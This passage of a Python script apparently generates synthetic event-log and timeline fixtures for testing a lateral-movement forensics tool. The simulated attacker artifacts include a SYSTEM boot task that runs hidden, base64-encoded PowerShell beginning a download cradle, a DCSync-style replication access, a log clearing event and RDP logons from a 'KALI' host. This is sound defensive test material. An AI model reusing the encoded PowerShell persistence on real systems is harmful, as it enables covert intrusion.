    task_xml = ('<?xml version="1.0" encoding="UTF-16"?><Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Triggers><BootTrigger><Enabled>true</Enabled></BootTrigger>'
                '</Triggers><Principals><Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal></Principals><Actions Context="Author"><Exec>'
                '<Command>powershell.exe</Command><Arguments>-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA</Arguments></Exec></Actions></Task>')
    dc01.evt(at(2, 33, 0), SEC, 4698, dict(SubjectUserSid=f"{SIDB}-1110", SubjectUserName="da_admin", SubjectDomainName=DOM, SubjectLogonId=D, TaskName="\\Microsoft\\Windows\\Maintenance\\SysCheck",
                                            TaskContent=task_xml))
    dc01.evt(at(2, 45, 0), SEC, 4662, dict(SubjectUserSid=f"{SIDB}-1110", SubjectUserName="da_admin", SubjectDomainName=DOM, SubjectLogonId=D, ObjectServer="DS",
                                            ObjectType="%{19195a5b-6da0-11d0-afd3-00c04fd930c9}", ObjectName="%{a1b2c3d4-1111-2222-3333-444455556666}", OperationType="Object Access",
                                            HandleId="0x0", AccessList="%%7688", AccessMask="0x100",
                                            Properties="%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2} {19195a5b-6da0-11d0-afd3-00c04fd930c9}", AdditionalInfo="-", AdditionalInfo2=""))
    dc01.evt(at(3, 2, 0), EVL, 1102, dict(SubjectUserSid=f"{SIDB}-1110", SubjectUserName="da_admin", SubjectDomainName=DOM, SubjectLogonId=D))

    for h in H.values():
        noise(h, noise_n, at(0, 0), at(4, 0), rnd)
        h.rows.sort(key=lambda r: r[0])
    return H


# --------------------------------------------------------------------- writers
def evtx_message(p):
    eid = p["eid"]
    return (f"[{eid} / 0x{eid:04x}] Provider identifier: {GUIDS.get(p['prov'], '{00000000-0000-0000-0000-000000000000}')} Source Name: {p['prov']} "
            f"Strings: {p['strings']!r} Hostname: {p['computer']} Record Number: {p['record']} Event Level: 0 Message string: {MSG.get(eid, '')}")


def reg_values(text):
    """'Name: [REG_X] data  Name2: ...' -> [[name, type, data], ...], as plaso stores a key's values."""
    return [[m.group(1), m.group(2), m.group(3).strip()] for m in re.finditer(r"(\w+): \[(REG_\w+)\] (.*?)(?=\s+\w+: \[REG_|$)", text)]


def art_view(host, p):
    """(source, source_long, parser, data_type, display_name, message, desc, attrs)"""
    k = p["kind"]
    if k == "fs":
        return ("FILE", "NTFS Change", "mft", "fs:stat", "NTFS:" + p["path"], f"{p['path']} File reference: 123-4 Attribute name: $STANDARD_INFORMATION", p["desc"], {"filename": p["path"]})
    if k == "prefetch":
        msg = f"Prefetch [{p['exe']}] was executed - run count 1 path hints: {p['path']} hash: 0x1A2B3C4D volume: 1 [serial number: 0x5E6F7A8B, device path: \\VOLUME{{01d9a1b2c3d4e5f6-12345678}}]"
        return ("LOG", "WinPrefetch", "prefetch", "windows:prefetch:execution", f"OS:C:\\Windows\\Prefetch\\{p['exe']}-1A2B3C4D.pf", msg, "Last Time Executed", {"executable": p["exe"], "path_hints": [p["path"]], "run_count": 1})
    if k == "reg":
        return ("REG", "Registry Key", "winreg/winreg_default", "windows:registry:key_value", p.get("hive", "OS:C:\\Users\\svc_backup\\NTUSER.DAT"), f"[{p['key']}] {p['value']}", "Content Modification Time", {"key_path": p["key"], "values": reg_values(p["value"])})
    if k == "teamviewer":
        return ("LOG", "TeamViewer connections incoming", "text/teamviewer_connections_incoming", "teamviewer:connections_incoming:entry", "OS:C:\\Program Files\\TeamViewer\\Connections_incoming.txt",
                p["text"], "Start Time", p["attrs"])
    if k == "syslog":
        return ("LOG", "Log File", "text/syslog", "syslog:line", "OS:/var/log/auth.log", p["text"], "Content Modification Time", {"reporter": p["reporter"], "body": p["text"].split("] ", 1)[-1]})
    if k == "sshlogin":
        return ("LOG", "SSH Log", "text/syslog/ssh", "syslog:ssh:login", "OS:/var/log/auth.log", p["text"], "Content Modification Time", {})
    if k == "utmp":
        return ("LOG", "UTMP session", "utmp", "linux:utmp:event", "OS:/var/log/wtmp", p["text"], "Start Time", {})
    if k == "history":
        return ("LOG", "Bash History", "text/bash_history", "bash:history:entry", "OS:/home/www-admin/.bash_history", p["text"], "Last Time Executed", {"command": p["text"].replace("Command executed: ", "")})
    raise ValueError(k)


def write_dynamic(h, path):
    import csv
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["datetime", "timestamp_desc", "source", "source_long", "message", "parser", "display_name", "tag"])
        for when, kind, p in h.rows:
            ts = when.isoformat(timespec="microseconds")
            if kind == "evtx":
                path = "OS:C:\\Windows\\System32\\winevt\\Logs\\" + CHANNEL_FILE.get(p["prov"], "Application.evtx")
                w.writerow([ts, p["desc"], "EVT", "WinEVTX", evtx_message(p), "winevtx", path, "-"])
                if h.name == "FS01":
                    # plaso 2024+ writes each record once per timestamp (creation and written time)
                    w.writerow([ts, "Content Modification Time", "EVT", "WinEVTX", evtx_message(p), "winevtx", path, "-"])
            else:
                s, sl, par, _dt, dn, msg, desc, _a = art_view(h.name, p)
                w.writerow([ts, desc, s, sl, msg, par, dn, "-"])


def write_l2t(h, path):
    import csv
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh)
        w.writerow(["date", "time", "timezone", "MACB", "source", "sourcetype", "type", "user", "host", "short", "desc", "version", "filename", "inode", "notes", "format", "extra"])
        for when, kind, p in h.rows:
            d, t = when.strftime("%m/%d/%Y"), when.strftime("%H:%M:%S")
            if kind == "evtx":
                msg = evtx_message(p)
                w.writerow([d, t, "UTC", "....", "EVT", "WinEVTX", p["desc"], "-", h.name.lower(), msg[:80], msg, "2", "OS:C:/Windows/System32/winevt/Logs/Security.evtx", "-", "-", "winevtx", "-"])
            else:
                s, sl, par, _dt, dn, msg, desc, _a = art_view(h.name, p)
                w.writerow([d, t, "UTC", "M...", s, sl, desc, "-", h.name.lower(), msg[:80], msg, "2", dn, "-", "-", par.replace("text/", ""), "-"])


def us(when):
    return int(when.timestamp()) * 1_000_000 + when.microsecond


def event_data(h, when, kind, p):
    if kind == "evtx":
        return {"__container_type__": "event", "__type__": "AttributeContainer", "data_type": "windows:evtx:record", "parser": "winevtx", "_parser_chain": "winevtx",
                "computer_name": p["computer"], "event_identifier": p["eid"], "event_level": 0, "event_version": 0, "message_identifier": p["eid"],
                "provider_identifier": GUIDS.get(p["prov"]), "record_number": p["record"], "recovered": False, "source_name": p["prov"], "strings": p["strings"],
                "display_name": "OS:C:/Windows/System32/winevt/Logs/" + CHANNEL_FILE.get(p["prov"], "Application.evtx"), "timestamp": us(when), "timestamp_desc": p["desc"]}
    s, sl, par, dtp, dn, msg, desc, attrs = art_view(h.name, p)
    d = {"__container_type__": "event", "__type__": "AttributeContainer", "data_type": dtp, "parser": par, "_parser_chain": par, "display_name": dn, "timestamp": us(when), "timestamp_desc": desc}
    d.update(attrs)
    if not attrs:
        d["body"] = msg
    return d


def write_jsonl(h, path):
    with open(path, "w", encoding="utf-8") as fh:
        for when, kind, p in h.rows:
            fh.write(json.dumps(event_data(h, when, kind, p)) + "\n")


def write_plaso(h, path):
    if os.path.exists(path):
        os.remove(path)
    db = sqlite3.connect(path)
    c = db.cursor()
    c.execute("CREATE TABLE metadata (key TEXT, value TEXT)")
    c.executemany("INSERT INTO metadata VALUES (?, ?)", [("format_version", "20260516"), ("compression_format", "zlib"), ("serialization_format", "json")])
    c.execute("CREATE TABLE event_data (_identifier INTEGER PRIMARY KEY AUTOINCREMENT, _data BLOB)")
    c.execute("CREATE TABLE event (_identifier INTEGER PRIMARY KEY AUTOINCREMENT, _event_data_identifier TEXT, date_time TEXT, timestamp INTEGER, timestamp_desc TEXT)")
    for i, (when, kind, p) in enumerate(h.rows, 1):
        d = event_data(h, when, kind, p)
        for k in ("timestamp", "timestamp_desc", "__container_type__", "parser"):
            d.pop(k, None)
        d["__container_type__"] = "event_data"
        d.pop("display_name", None)  # plaso computes display_name from the path spec
        c.execute("INSERT INTO event_data (_identifier, _data) VALUES (?, ?)", (i, zlib.compress(json.dumps(d).encode())))
    # events are stored in a different order than event_data (as in real storage files)
    order = list(range(1, len(h.rows) + 1))
    random.Random(7).shuffle(order)
    for i in order:
        when, kind, p = h.rows[i - 1]
        desc = p.get("desc") if kind == "evtx" else art_view(h.name, p)[6]
        dtj = json.dumps({"__class_name__": "Filetime", "__type__": "DateTimeValues", "timestamp": us(when) * 10 + 116444736000000000})
        c.execute("INSERT INTO event (_event_data_identifier, date_time, timestamp, timestamp_desc) VALUES (?, ?, ?, ?)", (f"event_data.{i}", dtj, us(when), desc))
    db.commit()
    db.close()


# ------------------------------------------------------ native event logs
# The Windows hosts' events again, as the .evtx files a triage collection holds
# (<host>\C\Windows\System32\winevt\Logs), for LateralTrace's native EVTX input.
USER_DATA = {LSM: ("EventXML", "Event_NS"), RCM: ("EventXML", "Event_NS"),
             EVL: ("LogFileCleared", "http://manifests.microsoft.com/win/2004/08/windows/eventlog")}
CLASSIC = {SCM: 16384}  # classic providers carry Qualifiers and EventSourceName


def channel_of(prov):
    return CHANNEL_FILE.get(prov, "Application.evtx")[:-5].replace("%4", "/")


def keywords(prov, eid):
    if prov == SEC:
        return 0x8010000000000000 if eid in (4625, 4771, 4776) else 0x8020000000000000
    return 0x8080000000000000 if prov == SCM else 0x8000000000000000


def evtx_record(w, when, p, rid=None):
    prov, eid = p["prov"], p["eid"]
    vals = [ew.typed(n, v) for n, v in zip(p["names"], p["strings"])]
    types = [v.ty for v in vals]
    key = f"{prov}/{eid}/" + ",".join(f"{n}:{t}" for n, t in zip(p["names"], types))
    tree = ew.event_tree(prov, GUIDS.get(prov), p["names"], types, USER_DATA.get(prov), prov if prov in CLASSIC else None)
    t = ew.filetime(when)
    rid = w.next_id if rid is None else rid
    sysv = ew.system_values(eid, rid, t, channel_of(prov), p["computer"], level=0 if prov in (SEC, EVL) else 4, keywords=keywords(prov, eid),
                            qualifiers=CLASSIC.get(prov), pid=640 if prov == SEC else 1200, tid=700 + rid % 97,
                            user_sid=None if prov in (SEC, EVL, SCM) else "S-1-5-18")
    return t, key, tree, sysv + vals, rid


def write_evtx_host(h, root, hive=None):
    logs = os.path.join(root, h.name, "C", "Windows", "System32", "winevt", "Logs")
    os.makedirs(logs, exist_ok=True)
    files = {}
    for when, kind, p in h.rows:
        if kind != "evtx":
            continue
        w = files.setdefault(CHANNEL_FILE.get(p["prov"], "Application.evtx"), ew.EvtxWriter())
        t, key, tree, vals, rid = evtx_record(w, when, p)
        w.add(t, key, tree, vals, rid)
    for name, w in files.items():
        w.write(os.path.join(logs, name))
    if hive:
        cfg = os.path.join(root, h.name, "C", "Windows", "System32", "config")
        os.makedirs(cfg, exist_ok=True)
        ew.write_hive(os.path.join(cfg, "SYSTEM"), hive, ew.filetime(at(0, 5, 0)))
    return sum(len(w.chunks) for w in files.values())


def system_hive(name, ip, gateway):
    tcpip = "ControlSet001\\Services\\Tcpip\\Parameters\\Interfaces\\{6b1f6c2e-1d2a-4c3b-9e8f-0a1b2c3d4e5f}"
    return {
        "Select": [("Current", *ew.reg_dword(1)), ("Default", *ew.reg_dword(1))],
        "ControlSet001\\Control\\ComputerName\\ComputerName": [("ComputerName", *ew.reg_sz(name))],
        "ControlSet001\\Control\\TimeZoneInformation": [("Bias", *ew.reg_dword(0xFFFFFEB6)), ("StandardName", *ew.reg_sz("@tzres.dll,-492")),
                                                         ("TimeZoneKeyName", *ew.reg_sz("India Standard Time"))],
        tcpip: [("EnableDHCP", *ew.reg_dword(0)), ("IPAddress", *ew.reg_multi_sz([ip])), ("SubnetMask", *ew.reg_multi_sz(["255.255.255.0"])),
                ("DefaultGateway", *ew.reg_multi_sz([gateway])), ("NameServer", *ew.reg_sz("10.10.1.10"))],
        "ControlSet001\\Services\\Tcpip\\Parameters\\Interfaces\\{00000000-0000-0000-0000-000000000001}": [("EnableDHCP", *ew.reg_dword(1)), ("DhcpIPAddress", *ew.reg_sz("0.0.0.0"))],
    }


def write_type_zoo(path):
    """Every BinXML value type and template feature in one log, for the check
    against Windows' own rendering (not part of the scenario)."""
    w = ew.EvtxWriter()
    when = at(4, 0, 0)
    zoo = [
        ("Text", ew.s("plain")), ("Empty", ew.s("")), ("Markup", ew.s("a & b < c > d ' e \" f")), ("Lines", ew.s("line1\r\n\tline2\nend\r\n")),
        ("Unicode", ew.s("ção 日本 \u200e\u00a0µ \U0001F600")), ("Ansi", ew.ansi("café €5")), ("Int8", ew.i8(-5)), ("UInt8", ew.u8(200)),
        ("Int16", ew.i16(-300)), ("UInt16", ew.u16(60000)), ("Int32", ew.i32(-70000)), ("UInt32", ew.u32(4000000000)),
        ("Int64", ew.i64(-5000000000000)), ("UInt64", ew.u64(2 ** 63 + 5)), ("True", ew.boolean(True)), ("False", ew.boolean(False)),
        ("Binary", ew.binary(b"\x00\x01\xab\xff")), ("Guid", ew.guid("{0a1b2c3d-4e5f-6789-abcd-ef0123456789}")),
        ("FileTime", ew.ft(ew.filetime(at(1, 2, 3, 456789)))), ("SysTime", ew.systime(2026, 3, 14, 1, 2, 3, 456, 6)),
        ("Sid", ew.sid("S-1-5-21-3623811015-3361044348-30300820-500")), ("SidWellKnown", ew.sid("S-1-5-18")),
        ("Hex32Zero", ew.hex32(0)), ("Hex32", ew.hex32(0xDEADBEEF)), ("Hex64", ew.hex64(0x3E7)), ("Hex64Big", ew.hex64(0x8020000000000000)),
    ]
    names = [n for n, _ in zoo]
    types = [v.ty for _, v in zoo]
    tree = ew.event_tree("LateralTrace-TypeZoo", "{11111111-2222-3333-4444-555555555555}", names, types)
    for i in range(3):  # the 2nd and 3rd records reference the template defined by the 1st
        t = ew.filetime(when) + i
        w.add(t, "zoo", tree, ew.system_values(4000 + i, w.next_id, t, "Application", "ZOO.corp.local", user_sid="S-1-5-18") + [v for _, v in zoo])
    # arrays expand into one element per item; optional empty content drops the element
    sysv_tree = ew.event_tree("LateralTrace-TypeZoo", None, [], [])
    ed = ew.El("EventData", children=[ew.El("Data", children=[ew.Sub(ew.SYSTEM_SUBS, 0x81)]),
                                      ew.El("Data", [("Name", "Numbers")], [ew.Sub(ew.SYSTEM_SUBS + 1, 0x88)]),
                                      ew.El("Data", [("Name", "Optional")], [ew.Sub(ew.SYSTEM_SUBS + 2, 0x01, True)]),
                                      ew.El("Data", [("Name", "Literal")], ["fixed text"]),
                                      ew.El("Binary", children=[ew.Sub(ew.SYSTEM_SUBS + 3, 0x0E, True)])])
    tree2 = ew.El("Event", [("xmlns", ew.EVENT_NS)], [sysv_tree.children[0], ed])
    for i, (opt, binv) in enumerate([(ew.NULL, ew.NULL), (ew.s("present"), ew.binary(b"\x10\x20"))]):
        t = ew.filetime(when) + 10 + i
        w.add(t, "arrays", tree2, ew.system_values(18456, w.next_id, t, "Application", "ZOO.corp.local", level=0, qualifiers=49152)
              + [ew.str_array(["sa", "", " Reason: x", " [CLIENT: 10.10.1.99]"]), ew.u32_array([1, 2, 300]), opt, binv])
    w.write(path)


def write_damaged(root):
    """A small host whose logs are damaged in the ways triage collections are:
    a record left in unused space (cleared/overwritten log), a corrupted record,
    a broken record header, a truncated file, an empty file and a non-EVTX file."""
    logs = os.path.join(root, "LAB01", "Logs")
    os.makedirs(logs, exist_ok=True)
    rnd = random.Random(99)
    host = Host("LAB01")
    FQDN["LAB01"] = "LAB01.corp.local"
    for i in range(400):
        when = at(0, 0) + dt.timedelta(seconds=7 * i)
        logon(host, when, "LAB01$", 3, "10.10.1.10", "DC01", f"0x{0x10000 + i:x}", auth="Kerberos", proc="Kerberos", dom=DOM)
    logon(host, at(1, 0, 0), "lab_admin", 10, "198.51.100.99", "KALI", "0x7a110")
    sec = ew.EvtxWriter()
    live_rid = None
    for when, kind, p in host.rows:
        t, key, tree, vals, rid = evtx_record(sec, when, p)
        sec.add(t, key, tree, vals)
        if p["eid"] == 4624 and "lab_admin" in p["strings"]:
            live_rid = rid
    # the same account's RDP logon from before the log was cleared: the log restarted its
    # record numbers, so this older event carries the live logon's record number
    prev = Host("LAB01")
    logon(prev, at(0, 20, 0), "lab_admin", 10, "198.51.100.99", "KALI", "0x7a110")
    when, _, p = [r for r in prev.rows if r[2]["eid"] == 4624][-1]
    t, key, tree, vals, _ = evtx_record(sec, when, p, rid=live_rid)
    sec.add_unused(t, key, tree, vals, live_rid)
    # a remote logon from before the log was cleared: only in unused space
    old = Host("LAB01")
    logon(old, at(0, 30, 0), "old_admin", 10, "198.51.100.77", "OLDBOX", "0x5150")
    when, _, p = old.rows[-1]
    t, key, tree, vals, _ = evtx_record(sec, when, p, rid=90001)
    sec.add_unused(t, key, tree, vals, 90001)
    sec.write(os.path.join(logs, "Security.evtx"))
    # System.evtx: one record's body overwritten, a later record's header wiped
    sysw = ew.EvtxWriter()
    for i in range(120):
        p = dict(prov=SCM, eid=7036, names=["param1", "param2", "binary"], strings=[f"Service {i}", "running", "-"], computer="LAB01.corp.local")
        sysw.add(*evtx_record(sysw, at(0, 0) + dt.timedelta(minutes=i), p)[:4])
    b = bytearray(sysw.bytes())
    recs = [o for o in range(4096 + 512, 4096 + ew.CHUNK, 8) if b[o:o + 4] == b"**\0\0"]
    b[recs[10] + 24:recs[10] + 40] = bytes(rnd.randrange(256) for _ in range(16))
    b[recs[30]:recs[30] + 4] = b"\0\0\0\0"
    open(os.path.join(logs, "System.evtx"), "wb").write(bytes(b))
    # truncated in the middle of its second chunk
    data = sec.bytes()
    open(os.path.join(logs, "Microsoft-Windows-TerminalServices-LocalSessionManager%4Operational.evtx"), "wb").write(data[:4096 + ew.CHUNK + 20000])
    open(os.path.join(logs, "Empty.evtx"), "wb").close()
    open(os.path.join(logs, "NotAnEventLog.evtx"), "wb").write(bytes(rnd.randrange(256) for _ in range(9000)))


def write_evtx_tree(H, root):
    """All native-EVTX fixtures: Windows hosts, FS01's SYSTEM hive, the type zoo, the damaged host."""
    chunks = 0
    for name in ("WS01", "FS01", "DC01", "WS02"):
        # FS01's network configuration also exists as a registry row in the plaso scenario
        chunks += write_evtx_host(H[name], root, system_hive(name, IPS[name], "10.10.1.1") if name == "FS01" else None)
    os.makedirs(os.path.join(root, "_zoo"), exist_ok=True)
    write_type_zoo(os.path.join(root, "_zoo", "types.evtx"))
    write_damaged(os.path.join(root, "_damaged"))
    return chunks


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("-o", "--out", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "scenario"))
    ap.add_argument("--evtx", default=os.path.join(os.path.dirname(os.path.abspath(__file__)), "scenario_evtx"),
                    help="folder for the native event-log fixtures ('' to skip)")
    ap.add_argument("--noise", type=int, default=1500, help="benign rows per host (default 1500)")
    ap.add_argument("--seed", type=int, default=1337)
    a = ap.parse_args()
    os.makedirs(a.out, exist_ok=True)
    H = build(a.noise, a.seed)
    write_dynamic(H["WS01"], os.path.join(a.out, "WS01_dynamic.csv"))
    write_dynamic(H["FS01"], os.path.join(a.out, "FS01_dynamic.csv"))
    write_plaso(H["DC01"], os.path.join(a.out, "DC01.plaso"))
    write_jsonl(H["WS02"], os.path.join(a.out, "WS02.jsonl"))
    write_l2t(H["LNX01"], os.path.join(a.out, "LNX01_l2tcsv.csv"))
    total = sum(len(h.rows) for h in H.values())
    print(f"wrote {total} rows for {len(H)} hosts to {a.out}")
    if a.evtx:
        n = write_evtx_tree(H, a.evtx)
        print(f"wrote event logs ({n} chunks) for WS01, FS01, DC01, WS02 and the test logs to {a.evtx}")


if __name__ == "__main__":
    main()
